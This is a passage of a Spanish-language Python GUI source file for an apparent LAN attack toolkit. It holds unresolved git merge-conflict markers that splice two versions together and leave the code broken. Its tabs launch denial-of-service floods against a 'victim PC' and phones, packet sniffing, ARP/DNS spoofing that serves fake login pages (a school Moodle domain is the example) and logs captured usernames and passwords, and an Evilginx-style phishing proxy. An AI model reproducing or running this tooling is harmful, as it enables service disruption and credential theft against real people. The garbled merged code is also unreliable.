                    text=f"  🤖 Perfil: {lbl}{det} — Optimizado para SSDP & Radio Wi-Fi  ",
                    text_color=THEME["text_green"]
                )

        elif prof_id == "universal":
            if self.stress_modo:
                self.stress_modo.set("Mobile Stress — Universal (iOS / Android / Radio)")
            self._stress_update_port_presets("universal")
            self._stress_set_port("0")
            if self.stress_lbl_profile_status:
                self.stress_lbl_profile_status.configure(
                    text="  📱 Perfil: Móvil Universal — Ruptura DTIM & Saturación Wi-Fi  ",
                    text_color=THEME["text_amber"]
                )

        elif prof_id == "pc":
            if self.stress_modo:
                self.stress_modo.set("PC Slowdown — Modo Extremo (Todos)")
            self._stress_update_port_presets("pc")
            self._stress_set_port("0")
            if self.stress_lbl_profile_status:
                lbl = dev_label or "Ordenador PC (Windows / Linux)"
                det = " [Detectado]" if auto_detected else ""
                self.stress_lbl_profile_status.configure(
                    text=f"  💻 Perfil: {lbl}{det} — Optimizado para DPC/IRQ & Sockets  ",
                    text_color=THEME["text_cyan"]
                )

        else:  # auto
            self._stress_auto_detect_target()

        if self.stress_modo:
            self._stress_on_mode_change(self.stress_modo.get())

    def _stress_update_port_presets(self, prof_id: str):
        """Actualiza dinámicamente los botones de presets de puerto según el perfil."""
        if not self.stress_port_presets_frame:
            return

        for w in self.stress_port_presets_frame.winfo_children():
            w.destroy()

        if prof_id == "apple":
            presets = [("5353", "5353"), ("7000", "7000"), ("62078", "62078"), ("Radio", "0")]
        elif prof_id == "android":
            presets = [("1900", "1900"), ("5353", "5353"), ("8008", "8008"), ("Radio", "0")]
        elif prof_id == "universal":
            presets = [("Radio", "0"), ("5353", "5353"), ("1900", "1900"), ("80", "80")]
        else:  # pc o auto
            presets = [("80", "80"), ("443", "443"), ("445", "445"), ("Multi", "0")]

        for txt, val in presets:
            self._btn(
                self.stress_port_presets_frame, txt,
                lambda v=val: self._stress_set_port(v),
                THEME["slate_btn"], width=42 if len(txt) > 3 else 36, height=26, corner_radius=5,
                font=get_font("Segoe UI", 10, "bold")
            ).pack(side="left", padx=1)

    def _stress_auto_detect_target(self, dev_info: dict = None):
        """Detecta automáticamente si la IP introducida o seleccionada es PC o Móvil (Apple/Android)."""
        ip = self.stress_ip.get().strip() if self.stress_ip else ""
        if not ip:
            if self.stress_lbl_profile_status:
                self.stress_lbl_profile_status.configure(
                    text="  ● Auto-detección activa: Introduce IP o selecciona en Escáner  ",
                    text_color=THEME["text_cyan"]
                )
            return

        # 1. Si viene información directa del Escáner
        if dev_info:
            fab = (dev_info.get("fabricante") or "").lower()
            os_name = (dev_info.get("os") or "").lower()
            host = (dev_info.get("hostname") or "").lower()

            if any(k in fab or k in os_name or k in host for k in ["apple", "iphone", "ipad", "ios", "mac", "darwin"]):
                self._stress_set_profile("apple", auto_detected=True, dev_label=f"Apple ({dev_info.get('os') or 'iPhone/iPad'})")
                return
            elif any(k in fab or k in os_name or k in host for k in ["android", "samsung", "xiaomi", "redmi", "poco", "huawei", "pixel", "oneplus", "oppo", "vivo", "motorola"]):
                self._stress_set_profile("android", auto_detected=True, dev_label=f"Android ({dev_info.get('fabricante') or 'Smartphone'})")
                return
            elif any(k in fab or k in os_name or k in host for k in ["windows", "linux", "dell", "hp", "lenovo", "asus", "acer", "msi"]):
                self._stress_set_profile("pc", auto_detected=True, dev_label=f"PC ({dev_info.get('os') or 'Ordenador'})")
                return

        # 2. Buscar en los resultados del último escaneo en memoria
        if hasattr(self, '_scan_results_data') and self._scan_results_data:
            for item in self._scan_results_data:
                if item.get("ip") == ip:
                    return self._stress_auto_detect_target(dev_info=item)

        # 3. Consultar base de datos y OUI mediante StressModule
        prof_id, name, rec_mode, rec_port = self.stress_module.detect_target_profile(ip)
        self._stress_set_profile(prof_id, auto_detected=True, dev_label=name)

    def _stress_set_port(self, port_str):
        if self.stress_pto:
            self.stress_pto.delete(0, "end")
            self.stress_pto.insert(0, port_str)

    def _stress_set_threads(self, thr_str):
        if self.stress_threads:
            self.stress_threads.delete(0, "end")
            self.stress_threads.insert(0, thr_str)

    def _stress_on_mode_change(self, mode):
        info_map = {
            "Mobile Stress — Universal (iOS / Android / Radio)": "ℹ Móvil Universal: mDNS (PTR/TXT/ANY) + SSDP + servicios Apple/Android + DTIM Buster → Colapsa cualquier smartphone",
            "Mobile Stress — Apple iOS (iPhone / iPad / mDNS)": "ℹ Apple iOS: mDNS Bonjour multi-QTYPE (PTR/TXT/SRV/ANY), AirPlay, AWDL, HomeKit, Matter, Handoff + DTIM Buster Wi-Fi",
            "Mobile Stress — Android (Samsung / Xiaomi / SSDP)": "ℹ Android: SSDP M-SEARCH masivo, mDNS multi-QTYPE, Cast, Miracast, SmartThings, DeX, MIUI Cast + DTIM Buster Wi-Fi",
            "PC Slowdown — Modo Extremo (Todos)": "⚠ EXTREMO: Combina los 3 vectores de forma entrelazada (IRQ + Ancho de Banda + Tabla Sockets) → Máximo impacto sobre el PC víctima",
            "PC Slowdown — Tormenta IRQ / DPC": "ℹ Tormenta IRQ: Paquetes pequeños a miles de puertos distintos → Satura la cola de interrupciones del kernel remoto (DPC/IRQ) → Congela el sistema",
            "PC Slowdown — Saturar Ancho de Banda": "ℹ Saturación BW: Payloads MTU máximo (1472B) + fragmentación forzada → Llena el búfer del adaptador de red → Corta la conexión del PC",
            "PC Slowdown — Agotar Tabla Sockets": "ℹ Agotar Sockets: Inundación secuencial de puertos + bombardeo RPC/SMB → Llena conntrack/WFP del kernel → Bloquea nuevas conexiones",
            "UDP Multi-Port (Ralentizar PC)": "ℹ Legado: Tormentas de interrupciones DPC/IRQ en el adaptador de red (usar 'Modo Extremo' para mayor impacto)",
            "UDP Flood": "ℹ Capa 4 UDP: Inundación nativa CPython ultra-rápida (>35k pkt/s) a puerto fijo",
            "TCP Connection Flood": "ℹ Capa 4 TCP: Handshakes 3-Way completos para agotar descriptores (Inmune a SYN Cookies)",
            "Slowloris (Slow HTTP)": "ℹ Capa 7 Web: Mantiene conexiones lentas persistentes agotando slots de Apache/Nginx (Soporta HTTP y HTTPS)",
            "HTTP GET Flood": "ℹ Capa 7 Web: Conexiones concurrentes masivas sin caché con rotación de User-Agents",
            "HTTP POST Flood": "ℹ Capa 7 Web: Envío masivo de payloads aleatorios para agotar CPU y base de datos",
            "SYN Flood": "ℹ Capa 4 TCP: Ráfagas SYN con rotación de IP origen (Requiere Npcap/Scapy)",
            "Ping Flood": "ℹ Capa 3 ICMP: Ráfagas masivas de eco ICMP con payload grande (Requiere Npcap/Scapy)"
        }
        if self.stress_lbl_mode_info:
            self.stress_lbl_mode_info.configure(text=info_map.get(mode, ""))

        # Auto-ajuste de puerto recomendado al cambiar de modo
        curr_pto = (self.stress_pto.get() or "").strip() if self.stress_pto else ""
        if mode in ["HTTP GET Flood", "HTTP POST Flood", "Slowloris (Slow HTTP)", "TCP Connection Flood", "SYN Flood"]:
            if curr_pto in ["0", "", "5353", "1900"]:
                self._stress_set_port("80")
        elif mode == "Mobile Stress — Apple iOS (iPhone / iPad / mDNS)":
            if curr_pto in ["0", "", "80", "1900"]:
                self._stress_set_port("5353")
        elif mode == "Mobile Stress — Android (Samsung / Xiaomi / SSDP)":
            if curr_pto in ["0", "", "80", "5353"]:
                self._stress_set_port("1900")
        elif mode in [
            "Mobile Stress — Universal (iOS / Android / Radio)",
            "UDP Multi-Port (Ralentizar PC)",
            "PC Slowdown — Tormenta IRQ / DPC",
            "PC Slowdown — Saturar Ancho de Banda",
            "PC Slowdown — Agotar Tabla Sockets",
            "PC Slowdown — Modo Extremo (Todos)",
            "Ping Flood"
        ]:
            if curr_pto in ["5353", "1900"]:
                self._stress_set_port("0")

    def _stress_poll_telemetry(self):
        """Actualiza las tarjetas de telemetría en tiempo real mientras la prueba esté activa."""
        is_active = _estado.get("stress") or _estado.get("ddos")
        if is_active and is_active.is_set():
            stats = self.stress_module.get_stats()
            pkts = stats.get("pkts", 0)
            pps = stats.get("pps", 0.0)
            mbps = stats.get("mbps", 0.0)
            lat = stats.get("latency_ms")
            workers = stats.get("active_workers", 0)
            elapsed = stats.get("elapsed", 0.0)

            # 1. Tarjeta Latencia / Estado Objetivo
            if self.stress_lbl_latency_tile:
                if lat is not None:
                    if lat < 40:
                        self.stress_lbl_latency_tile.configure(text=f"{lat:.1f} ms · Estable", text_color=THEME["text_green"])
                    elif lat < 120:
                        self.stress_lbl_latency_tile.configure(text=f"{lat:.1f} ms · Lento", text_color=THEME["text_amber"])
                    else:
                        self.stress_lbl_latency_tile.configure(text=f"{lat:.1f} ms · Saturado", text_color=THEME["text_red"])
                else:
                    self.stress_lbl_latency_tile.configure(text="TIMEOUT (Sin respuesta)", text_color=THEME["text_red"])

            # 2. Tarjeta Tasa PPS
            if self.stress_lbl_pps_tile:
                self.stress_lbl_pps_tile.configure(text=f"~{pps:,.0f} pkt/s", text_color=THEME["text_cyan"])

            # 3. Tarjeta Ancho de Banda
            if self.stress_lbl_mbps_tile:
                mbps_bits = mbps * 8.0
                self.stress_lbl_mbps_tile.configure(text=f"{mbps:.2f} MB/s ({mbps_bits:.0f} Mb/s)", text_color=THEME["text_purple"])

            # 4. Tarjeta Total & Trabajadores
            if self.stress_lbl_total_tile:
                worker_txt = f"[{workers}T] " if workers else ""
                self.stress_lbl_total_tile.configure(text=f"{pkts:,} req {worker_txt}({elapsed:.0f}s)", text_color=THEME["text_green"])

            self._stress_poll_job = self.root.after(300, self._stress_poll_telemetry)
        else:
            self._stress_poll_job = None

    def _stress_start(self):
        modo = self.stress_modo.get() if self.stress_modo else "PC Slowdown — Modo Extremo (Todos)"
        needs_scapy = modo in ["SYN Flood", "Ping Flood"]
=======
        self.nb.set("⚡ ARP")

    def _scan_fill_ddos(self, ip: str):
        """Rellena el campo IP objetivo de la pestaña DDoS y cambia a esa pestaña."""
        if self.ddos_ip:
            self.ddos_ip.delete(0, "end")
            self.ddos_ip.insert(0, ip)
        self.nb.set("💥 DDoS")

    # ── DDoS ─────────────────────────────────────────────────────────────────
    def _build_ddos(self, p):
        """Construye la pestaña DDoS."""
        _pad(p)
        ctk.CTkLabel(p, text="DDoS Local — Denegación de servicio en LAN",
                     font=ctk.CTkFont(size=13, weight="bold"),
                     text_color="#546e7a").pack(anchor="w", padx=4, pady=(0, 6))

        self.ddos_ip      = _campo(p, "IP objetivo:",          "192.168.1.XX")
        self.ddos_pto     = _campo(p, "Puerto:",               valor="80",  width=70)
        self.ddos_threads = _campo(p, "Hilos (Multi-thread):", valor="50",  width=70)

        mode_row = ctk.CTkFrame(p, fg_color="transparent")
        mode_row.pack(fill="x", pady=3)
        ctk.CTkLabel(mode_row, text="Modo:", width=170, anchor="w",
                     font=ctk.CTkFont(size=12)).pack(side="left")
        self.ddos_modo = ctk.StringVar(value="SYN Flood")
        ctk.CTkOptionMenu(
            mode_row,
            values=["SYN Flood", "Ping Flood", "UDP Flood", "HTTP GET Flood", "HTTP POST Flood"],
            variable=self.ddos_modo, width=150,
            fg_color="#1a1a1a", button_color="#1565c0",
            font=ctk.CTkFont(size=12)
        ).pack(side="left")

        self.ddos_ua_rot = ctk.BooleanVar(value=True)
        ctk.CTkSwitch(mode_row, text="Rotación U-A",
                      variable=self.ddos_ua_rot,
                      font=ctk.CTkFont(size=11)).pack(side="left", padx=15)

        bf = _btn_row(p)
        self.ddos_start_btn = self._btn(bf, "▶ Lanzar DDoS", self._ddos_start, "#b71c1c")
        self.ddos_start_btn.pack(side="left", padx=(0, 10))
        self.ddos_stop_btn = self._btn(bf, "■ Detener", self._ddos_stop, "#37474f")
        self.ddos_stop_btn.configure(state="disabled")
        self.ddos_stop_btn.pack(side="left")

        _sep(p)
        self.ddos_out = _out(p, 8)

    def _ddos_start(self):
        modo = self.ddos_modo.get()
        needs_scapy = modo not in ["HTTP GET Flood", "HTTP POST Flood"]
>>>>>>> dea7042ecbd12bc4a834de86457ffd46b262f3fe
        if needs_scapy and not SCAPY_OK:
            self._npcap_warn()
            return

<<<<<<< HEAD
        ip = self.stress_ip.get().strip() if self.stress_ip else ""
=======
        ip = self.ddos_ip.get().strip()
>>>>>>> dea7042ecbd12bc4a834de86457ffd46b262f3fe
        if not ip:
            messagebox.showwarning("Aviso", "Introduce la IP del objetivo.")
            return
        try:
            ipaddress.ip_address(ip)
        except ValueError:
            messagebox.showwarning("Error de Entrada", "La IP objetivo no tiene un formato válido.")
            return

<<<<<<< HEAD
        raw_pto = (self.stress_pto.get() or "").strip().lower()
        if raw_pto in ["0", "", "multi", "auto", "radio", "wi-fi"]:
            pto = 0
        else:
            try:
                pto = int(raw_pto)
                if not (0 <= pto <= 65535):
                    raise ValueError()
            except ValueError:
                messagebox.showwarning("Error de Entrada", "El puerto debe ser un número entero entre 0 y 65535 (0 para Multi-Puerto / Radio).")
                return

        try:
            threads = int(self.stress_threads.get())
=======
        try:
            pto = int(self.ddos_pto.get())
            if not (1 <= pto <= 65535):
                raise ValueError()
        except ValueError:
            messagebox.showwarning("Error de Entrada", "El puerto debe ser un número entero entre 1 y 65535.")
            return

        try:
            threads = int(self.ddos_threads.get())
>>>>>>> dea7042ecbd12bc4a834de86457ffd46b262f3fe
            if not (1 <= threads <= 1000):
                raise ValueError()
        except ValueError:
            messagebox.showwarning("Error de Entrada", "Hilos: entero 1 a 1000.")
            return

<<<<<<< HEAD
        dur_val = self.stress_duration_var.get() if self.stress_duration_var else "Manual"
        dur_seconds = 0
        if dur_val and dur_val.endswith("s"):
            try:
                dur_seconds = int(dur_val[:-1])
            except ValueError:
                dur_seconds = 0

        use_ua = self.stress_ua_rot.get() if self.stress_ua_rot else True
        prof = self.stress_target_profile_var.get() if hasattr(self, 'stress_target_profile_var') and self.stress_target_profile_var else "auto"

        if self.stress_module.start_stress(
            ip, pto, modo, threads, use_ua,
            lambda txt: self._write(self.stress_out, txt), self._stress_stop,
            duration=dur_seconds,
            target_profile=prof
        ):
            self.stress_start_btn.configure(state="disabled", fg_color=THEME["slate_btn"])
            self.stress_stop_btn.configure(
                state="normal", fg_color=THEME["red"],
                hover_color=THEME["red_hover"], text_color=THEME["btn_text"]
            )
            self.stress_out.delete("1.0", "end")
            self._badge_set("stress", True)

            # Actualizar tarjetas de telemetría a estado activo
            if self.stress_status_badge:
                dur_badge = f" [⏱ {dur_seconds}s]" if dur_seconds > 0 else ""
                prof_tag = f" · {prof.upper()}" if prof != "auto" else ""
                self.stress_status_badge.configure(
                    text=f"  ⚡ PRUEBA ACTIVA{prof_tag}{dur_badge}  ",
                    text_color=THEME["text_red"]
                )
            if self.stress_lbl_latency_tile:
                self.stress_lbl_latency_tile.configure(text="Sondeando...", text_color=THEME["text_amber"])
            if self.stress_lbl_pps_tile:
                self.stress_lbl_pps_tile.configure(text="Calculando...", text_color=THEME["text_cyan"])
            if self.stress_lbl_mbps_tile:
                self.stress_lbl_mbps_tile.configure(text="Calculando...", text_color=THEME["text_purple"])
            if self.stress_lbl_total_tile:
                self.stress_lbl_total_tile.configure(text=f"0 req [{threads}T] (0s)", text_color=THEME["text_green"])

            # Iniciar actualización continua de telemetría
            self._stress_poll_telemetry()

    def _stress_stop(self):
        self.stress_module.stop_stress(lambda txt: self._write(self.stress_out, txt))
        self.stress_start_btn.configure(
            state="normal", fg_color=THEME["red"],
            hover_color=THEME["red_hover"], text_color=THEME["btn_text"]
        )
        self.stress_stop_btn.configure(state="disabled", fg_color=THEME["slate_btn"])
        self._badge_set("stress", False)

        if self.stress_status_badge:
            self.stress_status_badge.configure(text="  ● INACTIVO / REPOSO  ", text_color=THEME["text_muted"])
        if self.stress_lbl_latency_tile:
            self.stress_lbl_latency_tile.configure(text="● DETENIDO", text_color=THEME["text_muted"])
        if self.stress_lbl_pps_tile:
            self.stress_lbl_pps_tile.configure(text="0 pkt/s", text_color=THEME["text_cyan"])
        if self.stress_lbl_mbps_tile:
            self.stress_lbl_mbps_tile.configure(text="0.00 MB/s", text_color=THEME["text_purple"])
        if self._stress_poll_job:
            try:
                self.root.after_cancel(self._stress_poll_job)
            except Exception:
                pass
            self._stress_poll_job = None

    _build_ddos = _build_stress
=======
        use_ua = self.ddos_ua_rot.get()

        if self.ddos_module.start_attack(
            ip, pto, modo, threads, use_ua,
            lambda txt: self._write(self.ddos_out, txt), self._ddos_stop
        ):
            self.ddos_start_btn.configure(state="disabled", fg_color="#37474f")
            self.ddos_stop_btn.configure(state="normal",   fg_color="#b71c1c")
            self.ddos_out.delete("1.0", "end")
            self._badge_set("ddos", True)

    def _ddos_stop(self):
        self.ddos_module.stop_attack(lambda txt: self._write(self.ddos_out, txt))
        self.ddos_start_btn.configure(state="normal",   fg_color="#b71c1c")
        self.ddos_stop_btn.configure(state="disabled",  fg_color="#37474f")
        self._badge_set("ddos", False)

    # ── SNIFFER ───────────────────────────────────────────────────────────────
    def _build_sniffer(self, p):
        """Construye la pestaña Sniffer."""
        _pad(p)
        ctk.CTkLabel(p, text="Sniffer — Captura de paquetes en tiempo real",
                     font=ctk.CTkFont(size=13, weight="bold"),
                     text_color="#546e7a").pack(anchor="w", padx=4, pady=(0, 6))

        self.sniff_filtro = _campo(p, "Filtro BPF (vacío=todo):",
                                   "ej: tcp port 80  |  udp port 53", width=280)

        presets_row = ctk.CTkFrame(p, fg_color="transparent")
        presets_row.pack(fill="x", pady=(0, 6))
        ctk.CTkLabel(presets_row, text="Presets:", width=170, anchor="w",
                     font=ctk.CTkFont(size=12)).pack(side="left")
        for label, flt in [("HTTP", "tcp port 80"), ("DNS", "udp port 53"),
                            ("HTTPS", "tcp port 443"), ("ARP", "arp"), ("Todo", "")]:
            self._btn(presets_row, label, lambda f=flt: self._sniff_preset(f),
                      "#1a237e", width=62).pack(side="left", padx=2)

        bf = _btn_row(p)
        self.sniff_start_btn = self._btn(bf, "▶ Iniciar captura", self._sniff_start, "#6a1b9a")
        self.sniff_start_btn.pack(side="left", padx=(0, 10))
        self.sniff_stop_btn = self._btn(bf, "■ Detener", self._sniff_stop, "#37474f")
        self.sniff_stop_btn.configure(state="disabled")
        self.sniff_stop_btn.pack(side="left")
        self.sniff_count = ctk.CTkLabel(bf, text="0 pkts",
                                        font=ctk.CTkFont(size=11), text_color="#555555")
        self.sniff_count.pack(side="right", padx=10)

        _sep(p)
        self.sniff_out = _out(p, 12)
        self.logger_engine.reset_sniff_count()

    def _sniff_preset(self, flt):
        self.sniff_filtro.delete(0, "end")
        if flt:
            self.sniff_filtro.insert(0, flt)

    def _sniff_start(self):
        if not SCAPY_OK:
            self._npcap_warn()
            return

        filtro = self.sniff_filtro.get().strip()
        self.logger_engine.reset_sniff_count()

        if self.sniffer_module.start_capture(
            filtro,
            lambda txt: self._write(self.sniff_out, txt),
            lambda count: self._sniff_stop(count)
        ):
            self.sniff_start_btn.configure(state="disabled", fg_color="#37474f")
            self.sniff_stop_btn.configure(state="normal",    fg_color="#6a1b9a")
            self.sniff_out.delete("1.0", "end")
            self._write(self.sniff_out,
                        f"» Capturando — filtro: '{filtro or 'cualquier paquete'}'\n" + "─"*48 + "\n")
            self._log(f"[SNIFF] Iniciado. Filtro: '{filtro or 'ninguno'}'", "info")
            self._badge_set("sniff", True)

    def _sniff_stop(self, packet_count=0):
        self.sniffer_module.stop_capture(lambda txt: self._write(self.sniff_out, txt), packet_count)
        self.sniff_start_btn.configure(state="normal",   fg_color="#6a1b9a")
        self.sniff_stop_btn.configure(state="disabled",  fg_color="#37474f")
        self._badge_set("sniff", False)

    # ── DNS ──────────────────────────────────────────────────────────────────
    def _build_dns(self, p):
        """Construye la pestaña DNS Spoofing completa (ARP + DNS + HTTP)."""
        _pad(p)
        ctk.CTkLabel(p, text="DNS Spoofing — Ataque MITM completo",
                     font=ctk.CTkFont(size=13, weight="bold"),
                     text_color="#e65100").pack(anchor="w", padx=4, pady=(0, 2))
        ctk.CTkLabel(
            p,
            text="Intercepta peticiones DNS de la victima y le muestra una pagina falsa.",
            font=ctk.CTkFont(size=11), text_color="#546e7a"
        ).pack(anchor="w", padx=4, pady=(0, 8))
        self.dns_dom     = _campo(p, "Dominio a interceptar:", "ej: moodle.instituto.es", width=280)
        self.dns_victima = _campo(p, "IP de la victima:", "ej: 192.168.1.50", width=280)
        page_row = ctk.CTkFrame(p, fg_color="transparent")
        page_row.pack(fill="x", pady=3)
        ctk.CTkLabel(page_row, text="Pagina falsa a mostrar:", width=170, anchor="w",
                     font=ctk.CTkFont(size=12)).pack(side="left")
        paginas = self.dns_spoof_module.get_pages()
        self.dns_pagina_var = ctk.StringVar(value=paginas[0] if paginas else "Moodle (login)")
        ctk.CTkOptionMenu(
            page_row, values=paginas, variable=self.dns_pagina_var,
            width=260, fg_color="#111111", button_color="#e65100",
            font=ctk.CTkFont(size=11),
        ).pack(side="left", padx=(0, 8))
        _sep(p)
        info_frame = ctk.CTkFrame(p, fg_color="#0f1a0f", corner_radius=6,
                                  border_width=1, border_color="#1b5e20")
        info_frame.pack(fill="x", padx=2, pady=(0, 6))
        ctk.CTkLabel(
            info_frame,
            text=(
                "  Como funciona:\n"
                "  1. Envenena la tabla ARP de la victima (su trafico pasa por ti)\n"
                "  2. Intercepta sus peticiones DNS y responde con tu IP\n"
                "  3. Sirve la pagina falsa elegida en el puerto 80\n"
                "  4. Captura credenciales del formulario -> logs/dns_capturas.txt"
            ),
            font=ctk.CTkFont(size=10), text_color="#66bb6a",
            justify="left", anchor="w",
        ).pack(anchor="w", padx=8, pady=6)
        bf = _btn_row(p, pady=4)
        self.dns_start_btn = self._btn(bf, "Iniciar Ataque DNS", self._dns_start, "#c62828")
        self.dns_start_btn.pack(side="left", padx=(0, 10))
        self.dns_stop_btn = self._btn(bf, "Detener Todo", self._dns_stop, "#37474f")
        self.dns_stop_btn.configure(state="disabled")
        self.dns_stop_btn.pack(side="left", padx=(0, 10))
        self._btn(bf, "Ver capturas", self._dns_ver_capturas, "#1565c0").pack(side="left")
        _sep(p)
        ctk.CTkLabel(p, text="Log del ataque:",
                     font=ctk.CTkFont(size=10), text_color="#455a64").pack(anchor="w")
        self.dns_out = _out(p, 9)

    def _dns_start(self):
        if not SCAPY_OK:
            self._npcap_warn()
            return
        dominio = self.dns_dom.get().strip().lower()
        for prefix in ("https://", "http://", "www."):
            if dominio.startswith(prefix):
                dominio = dominio[len(prefix):]
        dominio = dominio.strip("/")
        if not dominio:
            messagebox.showwarning("Aviso", "Introduce el dominio a interceptar.\nEjemplo: moodle.instituto.es")
            return
        ip_victima = self.dns_victima.get().strip()
        if not ip_victima:
            messagebox.showwarning("Aviso", "Introduce la IP de la victima.")
            return
        try:
            import ipaddress as _ipa
            _ipa.ip_address(ip_victima)
        except ValueError:
            messagebox.showwarning("Error", f"IP no valida: {ip_victima!r}")
            return
        pagina = self.dns_pagina_var.get()
        self.dns_dom.delete(0, "end")
        self.dns_dom.insert(0, dominio)
        self.dns_start_btn.configure(state="disabled", fg_color="#37474f")
        self.dns_stop_btn.configure(state="normal", fg_color="#c62828")
        self.dns_out.delete("1.0", "end")
        self._badge_set("dns", True)
        def on_stop():
            self.root.after(0, lambda: self.dns_start_btn.configure(state="normal", fg_color="#c62828"))
            self.root.after(0, lambda: self.dns_stop_btn.configure(state="disabled", fg_color="#37474f"))
            self.root.after(0, lambda: self._badge_set("dns", False))
        self.dns_spoof_module.start_all(
            dominio=dominio, ip_victima=ip_victima, pagina=pagina,
            write_callback=lambda txt: self._write(self.dns_out, txt),
            on_stop_callback=on_stop,
        )
        self._log(f"[DNS] Ataque iniciado -> {dominio} ({ip_victima})", "warn")

    def _dns_stop(self):
        self.dns_spoof_module.stop_all(lambda txt: self._write(self.dns_out, txt))
        self.dns_start_btn.configure(state="normal", fg_color="#c62828")
        self.dns_stop_btn.configure(state="disabled", fg_color="#37474f")
        self._badge_set("dns", False)
        self._log("[DNS] Ataque detenido.", "warn")

    def _dns_ver_capturas(self):
        capturas = self.dns_spoof_module.get_capturas()
        self._write(self.dns_out, "\n" + "=" * 48 + "\n")
        self._write(self.dns_out, f"  Capturas totales: {len(capturas)}\n")
        self._write(self.dns_out, "=" * 48 + "\n")
        if not capturas:
            self._write(self.dns_out, "  (Sin capturas todavia)\n")
        else:
            for c in capturas:
                self._write(
                    self.dns_out,
                    f"  [{c.get('timestamp','')}] "
                    f"IP={c.get('ip_origen','')}  "
                    f"user={c.get('usuario','')}  "
                    f"pass={c.get('password','')}\n"
                )
        self._write(self.dns_out, "=" * 48 + "\n\n")

    # ── CAPTURA ──────────────────────────────────────────────────────────────
    def _build_captura(self, p):
        """Construye la pestaña CAPTURA — Proxy reverso dinámico."""
        _pad(p)
        ctk.CTkLabel(p, text="Reverse Proxy Dinámico (Evilginx2 Style)",
                     font=ctk.CTkFont(size=13, weight="bold"),
                     text_color="#b71c1c").pack(anchor="w", padx=4, pady=(0, 4))

        ctk.CTkLabel(
            p,
            text=f"Servidor escucha en puerto 80  |  IP local: {IP_LOCAL}",
            font=ctk.CTkFont(size=11), text_color="#455a64"
        ).pack(anchor="w", padx=4, pady=(0, 6))

        self.cap_target = _campo(p, "URL Real a clonar/interceptar:",
                                 "Ej: https://moodle.ejemplo.com", width=280)

        phish_row = ctk.CTkFrame(p, fg_color="transparent")
        phish_row.pack(fill="x", pady=4)
        ctk.CTkLabel(phish_row, text="Phishlet (Plantilla):", width=160, anchor="w",
                     font=ctk.CTkFont(size=12)).pack(side="left")

        phishlets = self.proxy_module.get_available_phishlets() or ["Ninguno"]
        self.cap_phishlet_var = ctk.StringVar(value=phishlets[0])
        ctk.CTkOptionMenu(phish_row, values=phishlets, variable=self.cap_phishlet_var, width=150,
                          fg_color="#111111", button_color="#880e4f",
                          font=ctk.CTkFont(size=12)).pack(side="left")

        bf_cap = _btn_row(p, pady=4)
        self.cap_proxy_btn = self._btn(
            bf_cap, "🎓 Activar Proxy Dinámico (Auto DNS+HTTP)",
            self._cap_proxy_dinamico, "#4a148c"
        )
        self.cap_proxy_btn.pack(side="left", padx=(0, 10))

        self.cap_stop_btn = self._btn(bf_cap, "■ Detener Servidor", self._cap_stop, "#37474f")
        self.cap_stop_btn.configure(state="disabled")
        self.cap_stop_btn.pack(side="left")

        _sep(p)
        ctk.CTkLabel(p, text="Log de capturas:",
                     font=ctk.CTkFont(size=10), text_color="#455a64").pack(anchor="w")
        self.cap_out = _out(p, 10)

    # ── Captura handlers ──────────────────────────────────────────────────────
    def _cap_stop(self):
        self.proxy_module.stop_server(lambda txt: self._write(self.cap_out, txt))
        self.cap_proxy_btn.configure(state="normal",   fg_color="#4a148c")
        self.cap_stop_btn.configure(state="disabled",  fg_color="#37474f")

    def _cap_proxy_dinamico(self):
        target = self.cap_target.get().strip()
        if not target or not target.startswith("http"):
            messagebox.showwarning("Error", "Introduce una URL válida que empiece por http:// o https://")
            return

        phishlet = self.cap_phishlet_var.get()
        if phishlet == "Ninguno":
            messagebox.showwarning("Error", "No se han detectado archivos JSON de phishlets en data/phishlets")
            return

        if self.proxy_module.activate_dynamic_proxy(
            target, phishlet, lambda txt: self._write(self.cap_out, txt)
        ):
            self.cap_proxy_btn.configure(state="disabled", fg_color="#37474f")
            self.cap_stop_btn.configure(state="normal",    fg_color="#880e4f")
>>>>>>> dea7042ecbd12bc4a834de86457ffd46b262f3fe


# ─────────────────────────────────────────────────────────────────────────────
if __name__ == "__main__":
<<<<<<< HEAD
    try:
        ventana = ctk.CTk()
        app = PinguExit(ventana)
        ventana.mainloop()
    except Exception as e:
        import traceback
        err_msg = traceback.format_exc()
        try:
            import ctypes
            ctypes.windll.user32.MessageBoxW(
                0,
                f"Se produjo un error al iniciar PingSuelto:\n\n{err_msg}",
                "PingSuelto - Error",
                0x10  # MB_ICONERROR
            )
        except Exception:
            print(err_msg, file=sys.stderr)
        sys.exit(1)
=======
    ventana = ctk.CTk()
    app = PinguExit(ventana)
    ventana.mainloop()

>>>>>>> dea7042ecbd12bc4a834de86457ffd46b262f3fe
